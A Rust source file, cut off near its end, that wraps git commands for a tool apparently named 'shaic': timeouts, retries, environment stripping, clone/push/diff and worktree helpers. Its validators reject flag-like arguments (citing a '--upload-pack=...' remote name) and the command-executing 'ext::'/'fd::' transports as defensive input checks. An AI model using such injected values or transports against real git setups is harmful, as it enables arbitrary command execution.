use std::io::{Read, Write};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::mpsc::{self, Receiver};
use std::time::{Duration, Instant};

use serde::Serialize;

use crate::error::{Error, Result};

/// Local git operations touch nothing but the disk, so anything this slow is
/// a hang, not work in progress.
const DEFAULT_TIMEOUT: Duration = Duration::from_secs(30);

/// Anything that talks to a remote gets far longer: the local budget made
/// cloning a store of any real size fail on a normal connection, which is a
/// worse failure than waiting.
const NETWORK_TIMEOUT: Duration = Duration::from_secs(300);

/// Transient remote failures get a few retries with backoff before surfacing.
const NETWORK_RETRIES: u32 = 3;
const RETRY_BASE_DELAY: Duration = Duration::from_secs(2);

/// The git object id of the empty tree. Diffing against it yields "every line
/// of every tracked file as an addition", which is what makes a first push —
/// with no `origin/<branch>` to compare against — fully scannable.
pub const EMPTY_TREE_OBJECT: &str = "4b825dc642cb6eb9a060e54bf8d69288fbee4904";

/// Passed through to the child process — everything else is stripped so a
/// crafted environment can't smuggle extra behavior into `git`.
const INHERITED_ENV_VARS: &[&str] = &[
    "PATH",
    "HOME",
    "USERPROFILE",
    "HOMEDRIVE",
    "HOMEPATH",
    "APPDATA",
    "LOCALAPPDATA",
    "SYSTEMROOT",
    "COMSPEC",
    "TEMP",
    "TMP",
    "SSH_AUTH_SOCK",
    "SSH_AGENT_PID",
    "USER",
];

/// Reject a remote URL/branch name that could be parsed as a flag instead of
/// a positional argument (e.g. a remote literally named `--upload-pack=...`).
fn reject_flaglike(value: &str, what: &str) -> Result<()> {
    if value.starts_with('-') {
        return Err(Error::InvalidRemote(format!(
            "{what} {value:?} looks like a command-line flag, refusing"
        )));
    }
    Ok(())
}

/// Allowlist the remote URL scheme to https/ssh/git/file (including the
/// scp-like `user@host:path` shorthand, which resolves to ssh, and plain
/// local filesystem paths, which resolve to `file://`). Reject `ext::`/`fd::`
/// transports (arbitrary command execution) and embedded credentials in the
/// URL itself.
pub fn validate_remote_url(url: &str) -> Result<()> {
    reject_flaglike(url, "remote url")?;
    if url.contains("ext::") || url.contains("fd::") {
        return Err(Error::InvalidRemote(format!(
            "remote transport in {url:?} is not allowed (only https, ssh, git, file)"
        )));
    }
    let scp_like = !url.contains("://") && url.contains('@') && url.contains(':');
    let local_path = is_local_filesystem_path(url);
    let scheme_ok = url.starts_with("https://")
        || url.starts_with("ssh://")
        || url.starts_with("git://")
        || url.starts_with("file://")
        || scp_like
        || local_path;
    if !scheme_ok {
        return Err(Error::InvalidRemote(format!(
            "unsupported remote scheme in {url:?} — only https, ssh, git, and local file paths are allowed"
        )));
    }
    if let Some(idx) = url.find("://") {
        let after_scheme = &url[idx + 3..];
        let userinfo = after_scheme.split('@').next().unwrap_or_default();
        if after_scheme.contains('@') && userinfo.contains(':') {
            return Err(Error::InvalidRemote(
                "remote url appears to contain embedded credentials — remove them and rely on a git credential helper".to_string(),
            ));
        }
    }
    Ok(())
}

/// Local clone remotes: Unix `/tmp/repo` and `.`, plus Windows `C:\…` / `C:/…`
/// and UNC `\\server\share`. Drive-letter paths must not be confused with
/// scp-like `user@host:path`.
fn is_local_filesystem_path(url: &str) -> bool {
    if url.contains("://") || url.contains('@') {
        return false;
    }
    if url.starts_with('/') || url.starts_with('.') {
        return true;
    }
    if url.starts_with("\\\\") || url.starts_with("//") {
        return true;
    }
    let bytes = url.as_bytes();
    bytes.len() >= 3
        && bytes[0].is_ascii_alphabetic()
        && bytes[1] == b':'
        && (bytes[2] == b'\\' || bytes[2] == b'/')
}

/// `Command::new("git")` already performs the PATH search — and unlike a
/// hand-rolled one it checks executability, honours the platform's rules, and
/// can't disagree with what the OS would actually exec. `env_clear()` below
/// runs after the program is chosen, so the lookup still uses the real PATH.
fn base_command(cwd: &Path) -> Result<Command> {
    let mut cmd = crate::proc::hidden("git");
    cmd.current_dir(cwd);
    cmd.env_clear();
    for var in INHERITED_ENV_VARS {
        if let Ok(v) = std::env::var(var) {
            cmd.env(var, v);
        }
    }
    cmd.env("GIT_TERMINAL_PROMPT", "0");
    cmd.env("GIT_ALLOW_PROTOCOL", "https:ssh:git:file");
    cmd.env(
        "GIT_SSH_COMMAND",
        "ssh -o BatchMode=yes -o StrictHostKeyChecking=accept-new",
    );
    Ok(cmd)
}

/// Read a pipe to EOF on its own thread, handing the bytes back over a
/// channel rather than a `JoinHandle`.
///
/// The channel is what makes the timeout in `run` real: joining a reader
/// thread can block forever even after the child is killed, because a
/// grandchild that inherited the pipe (`ssh` behind `git fetch` is the usual
/// one) keeps its write end open. A `Receiver` can be waited on with a
/// deadline and then simply dropped, abandoning the thread instead of the
/// caller.
fn drain_in_background<R: Read + Send + 'static>(mut pipe: R) -> Receiver<Vec<u8>> {
    let (tx, rx) = mpsc::channel();
    std::thread::spawn(move || {
        let mut buf = Vec::new();
        let _ = pipe.read_to_end(&mut buf);
        let _ = tx.send(buf);
    });
    rx
}

/// Run a git command with a timeout, draining stdout/stderr concurrently so a
/// chatty command can't deadlock on a full pipe buffer while we wait.
fn run(cmd: Command, timeout: Duration) -> Result<std::process::Output> {
    run_with_input(cmd, timeout, None)
}

/// As [`run`], with an optional stdin payload. The payload is written on its
/// own thread: a large enough `check-ignore --stdin` batch would otherwise fill
/// the pipe and block the child before it ever reads it.
fn run_with_input(
    mut cmd: Command,
    timeout: Duration,
    input: Option<Vec<u8>>,
) -> Result<std::process::Output> {
    if input.is_some() {
        cmd.stdin(Stdio::piped());
    } else {
        cmd.stdin(Stdio::null());
    }
    let mut child = cmd
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .map_err(|source| Error::Git(format!("could not run git: {source}")))?;

    if let Some(input) = input
        && let Some(mut stdin) = child.stdin.take()
    {
        std::thread::spawn(move || {
            let _ = stdin.write_all(&input);
        });
    }

    let stdout_rx = child
        .stdout
        .take()
        .map(drain_in_background)
        .ok_or_else(|| Error::Git("git stdout pipe was not created".to_string()))?;
    let stderr_rx = child
        .stderr
        .take()
        .map(drain_in_background)
        .ok_or_else(|| Error::Git("git stderr pipe was not created".to_string()))?;

    let start = Instant::now();
    let status = loop {
        if let Some(status) = child.try_wait().map_err(|source| Error::Io {
            path: PathBuf::new(),
            source,
        })? {
            break status;
        }
        if start.elapsed() > timeout {
            let _ = child.kill();
            let _ = child.wait();
            // Return without touching the readers: they may still be parked on
            // a pipe some grandchild holds open, and waiting on them here is
            // exactly the hang the timeout exists to prevent.
            return Err(Error::Git("git command timed out".to_string()));
        }
        std::thread::sleep(Duration::from_millis(25));
    };

    // The child is gone, so its output is complete and about to arrive. Wait
    // with a deadline anyway (a lingering grandchild can still hold the pipe),
    // and treat a miss as a failure rather than returning short output —
    // `push` scans this text for credentials, and silently truncating it would
    // turn a leak into a pass.
    let stdout = collect(&stdout_rx, timeout, "stdout")?;
    let stderr = collect(&stderr_rx, timeout, "stderr")?;
    Ok(std::process::Output {
        status,
        stdout,
        stderr,
    })
}

fn collect(rx: &Receiver<Vec<u8>>, timeout: Duration, what: &str) -> Result<Vec<u8>> {
    rx.recv_timeout(timeout)
        .map_err(|_| Error::Git(format!("git {what} could not be read to completion")))
}

fn run_git(cwd: &Path, args: &[&str]) -> Result<String> {
    run_git_within(cwd, args, DEFAULT_TIMEOUT)
}

fn run_git_within(cwd: &Path, args: &[&str], timeout: Duration) -> Result<String> {
    let output = run_git_raw(cwd, args, timeout)?;
    if !output.status.success() {
        return Err(Error::Git(format!(
            "git {} failed: {}",
            args.join(" "),
            String::from_utf8_lossy(&output.stderr).trim()
        )));
    }
    Ok(String::from_utf8_lossy(&output.stdout).into_owned())
}

/// Like `run_git_within`, but retries a few times on transient network errors.
fn run_git_within_retry(cwd: &Path, args: &[&str], timeout: Duration) -> Result<String> {
    let mut last_err: Option<Error> = None;
    for attempt in 0..NETWORK_RETRIES {
        match run_git_within(cwd, args, timeout) {
            Ok(out) => return Ok(out),
            Err(Error::Git(msg)) if is_transient_git_failure(&msg) => {
                last_err = Some(Error::Git(msg));
                if attempt + 1 < NETWORK_RETRIES {
                    let delay = RETRY_BASE_DELAY * (1 << attempt);
                    eprintln!(
                        "shaic: git {} failed (attempt {}/{NETWORK_RETRIES}), retrying in {}s…",
                        args.join(" "),
                        attempt + 1,
                        delay.as_secs()
                    );
                    std::thread::sleep(delay);
                }
            }
            Err(err) => return Err(err),
        }
    }
    Err(last_err.unwrap_or_else(|| {
        Error::Git(format!(
            "git {} failed after {NETWORK_RETRIES} attempts",
            args.join(" ")
        ))
    }))
}

fn is_transient_git_failure(message: &str) -> bool {
    let s = message.to_lowercase();
    s.contains("timed out")
        || s.contains("could not resolve host")
        || s.contains("connection timed out")
        || s.contains("connection reset")
        || s.contains("failed to connect")
        || s.contains("unable to access")
        || s.contains("network is unreachable")
        || s.contains("temporary failure")
        || s.contains("the remote end hung up")
        || s.contains("early eof")
        || s.contains("rpc failed")
        || s.contains("error: 502")
        || s.contains("error: 503")
        || s.contains("error: 504")
        || s.contains("service unavailable")
        || s.contains("bad gateway")
}

/// Run git and hand back the raw exit status, for the few commands where a
/// specific non-zero exit is an *answer* rather than a failure.
fn run_git_raw(cwd: &Path, args: &[&str], timeout: Duration) -> Result<std::process::Output> {
    let mut cmd = base_command(cwd)?;
    cmd.args(args);
    run(cmd, timeout)
}

pub fn init(root: &Path) -> Result<()> {
    run_git(root, &["init"])?;
    // Store markdown is LF in git; avoid Windows checkout rewriting `---`
    // frontmatter into CRLF that older parsers rejected.
    run_git(root, &["config", "core.autocrlf", "false"])?;
    Ok(())
}

pub fn clone(url: &str, dest: &Path) -> Result<()> {
    validate_remote_url(url)?;
    let parent = dest.parent().unwrap_or(Path::new("."));
    std::fs::create_dir_all(parent).map_err(|source| Error::Io {
        path: parent.to_path_buf(),
        source,
    })?;
    let dest_str = dest.to_string_lossy().into_owned();
    // Force LF in the working tree for this clone so frontmatter survives on
    // Windows runners with a global `core.autocrlf=true`.
    run_git_within_retry(
        parent,
        &["-c", "core.autocrlf=false", "clone", "--", url, &dest_str],
        NETWORK_TIMEOUT,
    )?;
    run_git(dest, &["config", "core.autocrlf", "false"])?;
    Ok(())
}

pub fn set_remote(root: &Path, url: &str) -> Result<()> {
    validate_remote_url(url)?;
    if run_git(root, &["remote", "get-url", "origin"]).is_ok() {
        run_git(root, &["remote", "set-url", "origin", "--", url])?;
    } else {
        run_git(root, &["remote", "add", "origin", "--", url])?;
    }
    Ok(())
}

/// Non-destructive reachability check, used by the setup wizard/doctor before
/// committing to clone/init.
pub fn ls_remote(url: &str) -> Result<()> {
    validate_remote_url(url)?;
    run_git_within_retry(Path::new("."), &["ls-remote", "--", url], NETWORK_TIMEOUT)?;
    Ok(())
}

pub fn current_branch(root: &Path) -> Result<String> {
    let out = run_git(root, &["rev-parse", "--abbrev-ref", "HEAD"])?;
    Ok(out.trim().to_string())
}

pub fn status_porcelain(root: &Path) -> Result<String> {
    run_git(root, &["status", "--porcelain"])
}

pub fn add_all(root: &Path) -> Result<()> {
    run_git(root, &["add", "-A"])?;
    Ok(())
}

pub fn diff_cached(root: &Path) -> Result<String> {
    run_git(root, &["diff", "--cached"])
}

pub fn diff_cached_stat(root: &Path) -> Result<String> {
    run_git(root, &["diff", "--cached", "--stat"])
}

/// Unstage everything, leaving the working tree untouched — used to undo the
/// `add -A` that precedes the push-time secret scan, so a rejected credential
/// isn't left sitting in the index for the next commit to pick up.
pub fn reset_mixed(root: &Path) -> Result<()> {
    if rev_parse(root, "HEAD").is_ok() {
        run_git(root, &["reset", "-q", "--mixed"])?;
    } else {
        // Nothing committed yet, so there's no HEAD to reset *to*; emptying
        // the index reaches the same "nothing is staged" state.
        run_git(root, &["read-tree", "--empty"])?;
    }
    Ok(())
}

pub fn commit(root: &Path, message: &str) -> Result<()> {
    run_git(root, &["commit", "-m", message])?;
    Ok(())
}

pub fn fetch(root: &Path) -> Result<()> {
    run_git_within_retry(root, &["fetch", "origin"], NETWORK_TIMEOUT)?;
    Ok(())
}

/// Whether the store's git repo has an `origin` remote configured — checked
/// before any `fetch`/`push`, which otherwise fail with a raw, unfriendly
/// git error (`fatal: 'origin' does not appear to be a git repository`) on a
/// store that was `init`ed without `--remote`.
pub fn has_remote(root: &Path) -> bool {
    origin_url(root).is_ok()
}

/// Current `origin` URL, if one is configured.
pub fn origin_url(root: &Path) -> Result<String> {
    let out = run_git(root, &["remote", "get-url", "origin"])?;
    Ok(out.trim().to_string())
}

/// Strip `user:password@` from a URL so a pasted credential never lands in
/// a TUI status line or `shaic doctor` output. Query-string tokens are left
/// alone — they're not a well-defined shape and over-redacting would hide
/// the host the user actually needs to read.
pub fn redact_userinfo(url: &str) -> String {
    let Some(scheme_end) = url.find("://") else {
        return url.to_string();
    };
    let after = &url[scheme_end + 3..];
    let Some(at) = after.find('@') else {
        return url.to_string();
    };
    let userinfo = &after[..at];
    if !userinfo.contains(':') {
        return url.to_string();
    }
    format!("{}://***@{}", &url[..scheme_end], &after[at + 1..])
}

/// Whether `origin/<branch>` exists yet — false for a brand new remote with
/// no commits, which is a normal "nothing to merge yet" state, not a
/// divergence.
pub fn remote_branch_exists(root: &Path, branch: &str) -> Result<bool> {
    reject_flaglike(branch, "branch")?;
    let target = format!("refs/remotes/origin/{branch}");
    Ok(run_git(root, &["rev-parse", "--verify", "--quiet", &target]).is_ok())
}

/// Whether `ancestor` is an ancestor of `descendant`.
///
/// `merge-base --is-ancestor` answers with its exit code — `1` means "no",
/// which is a result, not a failure. Anything else really is one.
fn is_ancestor(root: &Path, ancestor: &str, descendant: &str) -> Result<bool> {
    let output = run_git_raw(
        root,
        &["merge-base", "--is-ancestor", ancestor, descendant],
        DEFAULT_TIMEOUT,
    )?;
    match output.status.code() {
        Some(0) => Ok(true),
        Some(1) => Ok(false),
        _ => Err(Error::Git(format!(
            "git merge-base --is-ancestor {ancestor} {descendant} failed: {}",
            String::from_utf8_lossy(&output.stderr).trim()
        ))),
    }
}

/// Fast-forward-only merge. A genuine divergence is reported as
/// `Error::Diverged` — shaic never attempts a real merge/rebase, and the user
/// is pointed at plain git in the store directory. Any other failure (disk
/// full, corrupt object store, ...) keeps its real message instead of being
/// masked as divergence.
///
/// Divergence is decided from the commit graph, not from git's wording: the
/// previous version matched the string "fast-forward" in stderr, which is
/// whatever the user's git version and locale happen to print — under a
/// non-English locale every ordinary merge failure was reported as a
/// divergence, and a future rewording would report none at all.
pub fn merge_ff_only(root: &Path, branch: &str) -> Result<()> {
    reject_flaglike(branch, "branch")?;
    let target = format!("origin/{branch}");
    // An unborn HEAD (fresh `init`, nothing committed) has no commit to
    // compare with, so leave the decision to git itself.
    if rev_parse(root, "HEAD").is_ok() {
        // Local already contains origin's tip: ahead, or identical. Either way
        // there is nothing to fast-forward, and `--ff-only` would only mean
        // "already up to date".
        if is_ancestor(root, &target, "HEAD")? {
            return Ok(());
        }
        if !is_ancestor(root, "HEAD", &target)? {
            return Err(Error::Diverged {
                store: root.to_path_buf(),
            });
        }
    }
    run_git(root, &["merge", "--ff-only", &target])?;
    Ok(())
}

pub fn push(root: &Path, branch: &str) -> Result<()> {
    reject_flaglike(branch, "branch")?;
    run_git_within_retry(root, &["push", "origin", "--", branch], NETWORK_TIMEOUT)?;
    Ok(())
}

/// What HEAD has to be diffed against to see everything a push would publish.
///
/// With no `origin/<branch>` on the remote, *all* of local history is
/// outgoing, so the empty tree is the only honest base — otherwise the first
/// push, the one most likely to carry a credential committed before shaic was
/// ever involved, would be the one push nothing scanned.
pub fn outgoing_base(branch: &str, remote_branch_exists: bool) -> String {
    if remote_branch_exists {
        format!("origin/{branch}")
    } else {
        EMPTY_TREE_OBJECT.to_string()
    }
}

/// The patch between two revisions (or trees), as opposed to `diff_stat`'s
/// summary — the push-time secret scan needs the content, not the file names.
pub fn diff_range(root: &Path, from_rev: &str, to_rev: &str) -> Result<String> {
    reject_flaglike(from_rev, "revision")?;
    reject_flaglike(to_rev, "revision")?;
    let range = format!("{from_rev}..{to_rev}");
    run_git(root, &["diff", &range])
}

/// How many local commits are not on `origin/<branch>` yet. Returns `0` when
/// the remote branch does not exist (caller decides whether a first push is
/// still needed).
pub fn commits_ahead(root: &Path, branch: &str) -> Result<usize> {
    reject_flaglike(branch, "branch")?;
    if !remote_branch_exists(root, branch)? {
        return Ok(0);
    }
    let range = format!("origin/{branch}..HEAD");
    let out = run_git(root, &["rev-list", "--count", &range])?;
    Ok(out.trim().parse().unwrap_or(0))
}

/// Local commit count on HEAD — used when `origin/<branch>` does not exist
/// yet so a clean working tree can still mean "unpushed history".
pub fn commit_count_head(root: &Path) -> Result<usize> {
    let out = run_git(root, &["rev-list", "--count", "HEAD"])?;
    Ok(out.trim().parse().unwrap_or(0))
}

pub fn diff_stat(root: &Path, from_rev: &str, to_rev: &str) -> Result<String> {
    let range = format!("{from_rev}..{to_rev}");
    run_git(root, &["diff", "--stat", &range])
}

pub fn rev_parse(root: &Path, rev: &str) -> Result<String> {
    let out = run_git(root, &["rev-parse", rev])?;
    Ok(out.trim().to_string())
}

/// Read one file's bytes from a revision without touching the working tree.
/// The path is repository-relative and must already be known to be safe.
pub fn show_file(root: &Path, rev: &str, path: &str) -> Result<String> {
    reject_flaglike(rev, "revision")?;
    reject_flaglike(path, "path")?;
    let spec = format!("{rev}:{path}");
    run_git(root, &["cat-file", "blob", &spec])
}

/// Stage exactly the given repo-relative paths.
///
/// `-f` is deliberate: the app evaluator already decided the publish set, so
/// neither a global excludes file nor `.git/info/exclude` may silently drop one
/// of its files from the commit. The path list is always explicit — never
/// `add -A` — so unrelated working-tree files stay out.
pub fn add_paths(root: &Path, paths: &[String]) -> Result<()> {
    for chunk in paths.chunks(100) {
        let mut args: Vec<&str> = vec!["add", "-f", "--"];
        args.extend(chunk.iter().map(String::as_str));
        run_git(root, &args)?;
    }
    Ok(())
}

/// Remove exactly the given repo-relative paths from the index and the working
/// tree. `--ignore-unmatch` keeps a retry idempotent: a path that a previous
/// attempt already removed is not an error.
pub fn rm_paths(root: &Path, paths: &[String]) -> Result<()> {
    for chunk in paths.chunks(100) {
        let mut args: Vec<&str> = vec!["rm", "-r", "-q", "--ignore-unmatch", "--"];
        args.extend(chunk.iter().map(String::as_str));
        run_git(root, &args)?;
    }
    Ok(())
}

/// Empty the index and the working tree of the whole checkout (`git rm -rf .`).
/// The project-store creation runs this inside a fresh worktree, whose files
/// are all copies of the main store's HEAD; the main store itself is never
/// touched.
pub fn rm_all(root: &Path) -> Result<()> {
    run_git(root, &["rm", "-r", "-f", "-q", "--ignore-unmatch", "--", "."])?;
    Ok(())
}

/// Whether `paths` have staged changes. Exit code 1 from `diff --cached
/// --quiet` means "yes", which is a result rather than a failure.
fn has_staged_changes(root: &Path, paths: &[String]) -> Result<bool> {
    for chunk in paths.chunks(100) {
        let mut args: Vec<&str> = vec!["diff", "--cached", "--quiet", "--"];
        args.extend(chunk.iter().map(String::as_str));
        let output = run_git_raw(root, &args, DEFAULT_TIMEOUT)?;
        match output.status.code() {
            Some(0) => continue,
            Some(1) => return Ok(true),
            _ => {
                return Err(Error::Git(format!(
                    "git {} failed: {}",
                    args.join(" "),
                    String::from_utf8_lossy(&output.stderr).trim()
                )));
            }
        }
    }
    Ok(false)
}

/// Commit only the given paths. When they hold no staged change — a retry that
/// reuses an already committed metadata file — the current HEAD is returned
/// instead of failing, so the caller can keep the existing commit hash.
pub fn commit_paths(root: &Path, paths: &[String], message: &str) -> Result<String> {
    if paths.is_empty() {
        return Err(Error::Git("cannot commit without a path".to_string()));
    }
    if has_staged_changes(root, paths)? {
        let mut args: Vec<&str> = vec!["commit", "-m", message, "--"];
        args.extend(paths.iter().map(String::as_str));
        run_git(root, &args)?;
    }
    rev_parse(root, "HEAD")
}

/// Every path below `prefix` in the given revision, repo-relative and
/// `/`-separated. An unknown revision is an error; a prefix with no files is
/// an empty list.
pub fn ls_tree(root: &Path, rev: &str, prefix: &str) -> Result<Vec<String>> {
    reject_flaglike(rev, "revision")?;
    reject_flaglike(prefix, "path")?;
    let output = run_git(
        root,
        &["ls-tree", "-r", "-z", "--name-only", rev, "--", prefix],
    )?;
    Ok(output
        .split('\0')
        .filter(|path| !path.is_empty())
        .map(str::to_string)
        .collect())
}

/// Every tracked path that differs from `rev` below `prefix`, without reading
/// the files themselves. `rev` must resolve; callers check for an unborn HEAD
/// first.
pub fn diff_names(root: &Path, rev: &str, prefix: &str) -> Result<Vec<String>> {
    reject_flaglike(rev, "revision")?;
    reject_flaglike(prefix, "path")?;
    let output = run_git(root, &["diff", "--name-only", "-z", rev, "--", prefix])?;
    Ok(output
        .split('\0')
        .filter(|path| !path.is_empty())
        .map(str::to_string)
        .collect())
}

/// Every untracked path below `prefix`. Git's own ignore rules are not
/// applied: the app's evaluator decides what belongs to an asset, and this is
/// only used to find files a publish would newly include.
pub fn untracked_paths(root: &Path, prefix: &str) -> Result<Vec<String>> {
    reject_flaglike(prefix, "path")?;
    let output = run_git(root, &["ls-files", "--others", "-z", "--", prefix])?;
    Ok(output
        .split('\0')
        .filter(|path| !path.is_empty())
        .map(str::to_string)
        .collect())
}

/// Porcelain status restricted to the given paths. Empty means the paths match
/// HEAD and have no untracked siblings.
pub fn status_paths(root: &Path, paths: &[String]) -> Result<String> {
    if paths.is_empty() {
        return Ok(String::new());
    }
    let mut args: Vec<&str> = vec![
        "status",
        "--porcelain",
        "--untracked-files=normal",
        "--",
    ];
    args.extend(paths.iter().map(String::as_str));
    run_git(root, &args)
}

/// The git layer's ignore decision for exactly these repo-relative paths, with
/// the user's global excludes file disabled.
///
/// Diagnostics only: the app's own evaluator decides the publish set, so
/// neither publish nor scan calls this. It stays for callers that want to
/// explain why an inherited git rule would have hidden a path.
pub fn check_ignore(root: &Path, paths: &[String]) -> Result<Vec<String>> {
    check_ignore_with_excludes(root, paths, None)
}

/// As [`check_ignore`], with an explicit excludes file replacing the global
/// one. Kept alongside [`check_ignore`] for diagnostics.
pub fn check_ignore_with_excludes(
    root: &Path,
    paths: &[String],
    excludes_file: Option<&Path>,
) -> Result<Vec<String>> {
    if paths.is_empty() {
        return Ok(Vec::new());
    }
    let mut cmd = base_command(root)?;
    let excludes = excludes_file
        .map(|path| path.to_string_lossy().replace('\\', "/"))
        .unwrap_or_default();
    let config = format!("core.excludesFile={excludes}");
    cmd.args([
        "-c",
        &config,
        "check-ignore",
        "--no-index",
        "-z",
        "--stdin",
    ]);
    let mut input = Vec::with_capacity(paths.iter().map(|path| path.len() + 1).sum());
    for path in paths {
        input.extend_from_slice(path.as_bytes());
        input.push(0);
    }
    let output = run_with_input(cmd, DEFAULT_TIMEOUT, Some(input))?;
    match output.status.code() {
        Some(0) => Ok(String::from_utf8_lossy(&output.stdout)
            .split('\0')
            .filter(|path| !path.is_empty())
            .map(str::to_string)
            .collect()),
        Some(1) => Ok(Vec::new()),
        _ => Err(Error::Git(format!(
            "git check-ignore failed: {}",
            String::from_utf8_lossy(&output.stderr).trim()
        ))),
    }
}

/// The most recent commits touching any of the given paths, newest first, as
/// `(hash, subject, unix timestamp)`.
pub fn log_paths(
    root: &Path,
    paths: &[String],
    limit: usize,
) -> Result<Vec<(String, String, i64)>> {
    if paths.is_empty() {
        return Ok(Vec::new());
    }
    let limit = limit.max(1).to_string();
    let mut args: Vec<&str> = vec![
        "log",
        "-z",
        "--no-color",
        "--format=%H%x1f%s%x1f%at",
        "-n",
        &limit,
        "--",
    ];
    args.extend(paths.iter().map(String::as_str));
    let output = run_git(root, &args)?;
    let mut commits = Vec::new();
    for record in output.split('\0').filter(|record| !record.is_empty()) {
        let mut fields = record.splitn(3, '\u{1f}');
        let (Some(hash), Some(subject), Some(at)) = (fields.next(), fields.next(), fields.next())
        else {
            continue;
        };
        commits.push((
            hash.to_string(),
            subject.to_string(),
            at.trim().parse().unwrap_or(0),
        ));
    }
    Ok(commits)
}

/// One commit of the store's graph log, as the History tab renders it.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct GraphCommit {
    pub hash: String,
    pub short_hash: String,
    pub parents: Vec<String>,
    pub author: String,
    pub timestamp: i64,
    /// `%D` decorations: `HEAD -> main`, `tag: v1.2.3`, `origin/main`, …
    pub refs: Vec<String>,
    pub subject: String,
}

/// Every reachable commit, newest first by commit date, with its parents and
/// ref decorations. Read-only: this is what the History tab draws.
///
/// A freshly initialized store has no commit yet, and git refuses to walk an
/// unborn HEAD; that is an empty history, not a failure.
pub fn log_graph(root: &Path, limit: usize) -> Result<Vec<GraphCommit>> {
    let limit = limit.max(1).to_string();
    let format = "--format=%H%x1f%P%x1f%an%x1f%at%x1f%D%x1f%s%x1e";
    let output = match run_git(
        root,
        &[
            "log",
            "--all",
            "--date-order",
            "--no-color",
            format,
            "-n",
            &limit,
        ],
    ) {
        Ok(output) => output,
        Err(error) => {
            if root.join(".git").exists() && rev_parse(root, "HEAD").is_err() {
                return Ok(Vec::new());
            }
            return Err(error);
        }
    };
    Ok(parse_log_graph(&output))
}

/// Parse the `%x1e`-separated, `%x1f`-delimited output of `git log`.
fn parse_log_graph(text: &str) -> Vec<GraphCommit> {
    let mut commits = Vec::new();
    for record in text.split('\u{1e}') {
        // Git appends a newline after each `%x1e`, so every record but the
        // first starts with one.
        let record = record.trim_start_matches(['\n', '\r']);
        if record.is_empty() {
            continue;
        }
        let mut fields = record.splitn(6, '\u{1f}');
        let (
            Some(hash),
            Some(parents),
            Some(author),
            Some(at),
            Some(refs),
            Some(subject),
        ) = (
            fields.next(),
            fields.next(),
            fields.next(),
            fields.next(),
            fields.next(),
            fields.next(),
        )
        else {
            continue;
        };
        let hash = hash.trim();
        if hash.is_empty() {
            continue;
        }
        commits.push(GraphCommit {
            hash: hash.to_string(),
            short_hash: hash.chars().take(7).collect(),
            parents: parents.split_whitespace().map(str::to_string).collect(),
            author: author.to_string(),
            timestamp: at.trim().parse().unwrap_or(0),
            refs: parse_refs(refs),
            subject: subject.to_string(),
        });
    }
    commits
}

/// `%D` lists decorations as comma-separated entries; an empty field means the
/// commit carries no ref.
fn parse_refs(raw: &str) -> Vec<String> {
    raw.split(',')
        .map(str::trim)
        .filter(|entry| !entry.is_empty())
        .map(str::to_string)
        .collect()
}

/// Reset the index to `rev` while keeping the working tree: the abort path for
/// a metadata commit that was not pushed yet.
pub fn reset_mixed_to(root: &Path, rev: &str) -> Result<()> {
    reject_flaglike(rev, "revision")?;
    run_git(root, &["reset", "-q", "--mixed", rev])?;
    Ok(())
}

/// Restore the given paths from the index (the same content `rev_parse` cache
/// left there after [`reset_mixed_to`]).
pub fn checkout_paths(root: &Path, paths: &[String]) -> Result<()> {
    for chunk in paths.chunks(100) {
        let mut args: Vec<&str> = vec!["checkout", "--"];
        args.extend(chunk.iter().map(String::as_str));
        run_git(root, &args)?;
    }
    Ok(())
}

/// Push the current branch with the network timeout and retries. The v2
/// publisher calls this instead of the legacy whole-store `Store::push`.
pub fn push_only(root: &Path) -> Result<()> {
    let branch = current_branch(root)?;
    push(root, &branch)
}

/// Add a detached worktree of `root` at `path`. The worktree checks out the
/// main repository's current HEAD without taking any branch, which is the
/// starting point for an orphan project branch.
pub fn worktree_add_detached(root: &Path, path: &Path) -> Result<()> {
    let target = path.to_string_lossy().into_owned();
    run_git(root, &["worktree", "add", "--detach", "--", &target])?;
    Ok(())
}

/// Add a worktree of `root` at `path` on an existing branch.
pub fn worktree_add_branch(root: &Path, path: &Path, branch: &str) -> Result<()> {
    reject_flaglike(branch, "branch")?;
    let target = path.to_string_lossy().into_owned();
    run_git(root, &["worktree", "add", "--", &target, branch])?;
    Ok(())
}

/// Every branch `origin` carries, as names without the `origin/` prefix.
/// `origin/HEAD` is a symbolic ref, not a branch, and is left out.
pub fn remote_branches(root: &Path) -> Result<Vec<String>> {
    let output = run_git(
        root,
        &["for-each-ref", "--format=%(refname:short)", "refs/remotes/origin"],
    )?;
    Ok(output
        .lines()
        .map(str::trim)
        .filter_map(|line| line.strip_prefix("origin/"))
        .filter(|name| !name.is_empty() && *name != "HEAD")
        .map(str::to_string)
        .collect())
}

/// The remote's default branch, read from `origin/HEAD`; `None` when the
/// symbolic ref is missing (a local clone often does not carry it).
pub fn default_remote_branch(root: &Path) -> Option<String> {
    let output = run_git(
        root,
        &[
            "symbolic-ref",
            "--quiet",
            "--short",
            "refs/remotes/origin/HEAD",
        ],
    )
    .ok()?;
    let name = output.trim();
    name.strip_prefix("origin/")
        .filter(|branch| !branch.is_empty())
        .map(str::to_string)
}

/// Create a local branch that tracks `origin/<branch>`.
pub fn create_tracking_branch(root: &Path, branch: &str) -> Result<()> {
    reject_flaglike(branch, "branch")?;
    let remote = format!("origin/{branch}");
    run_git(root, &["branch", "--track", branch, &remote])?;
    Ok(())
}

/// Whether `branch` already tracks `remote_branch` (for example `origin/demo`).
pub fn branch_tracks(root: &Path, branch: &str, remote_branch: &str) -> Result<bool> {
    reject_flaglike(branch, "branch")?;
    let spec = format!("{branch}@{{upstream}}");
    match run_git(root, &["rev-parse", "--abbrev-ref", &spec]) {
        Ok(upstream) => Ok(upstream.trim() == remote_branch),
        Err(_) => Ok(false),
    }
}

/// Point `branch` at `origin/<branch>` as its upstream.
pub fn set_upstream(root: &Path, branch: &str) -> Result<()> {
    reject_flaglike(branch, "branch")?;
    let upstream = format!("origin/{branch}");
    let spec = format!("--set-upstream-to={upstream}");
    run_git(root, &["branch", &spec, branch])?;
    Ok(())
}

/// Every branch checked out in any worktree of `root`, from the porcelain
/// listing. Git refuses to check out the same branch twice, so callers use
/// this to report "branch already in use" before attempting a checkout.
pub fn worktree_branches(root: &Path) -> Result<Vec<String>> {
    let output = run_git(root, &["worktree", "list", "--porcelain"])?;
    let mut branches = Vec::new();
    for line in output.lines() {
        if let Some(branch) = line.strip_prefix("branch ") {
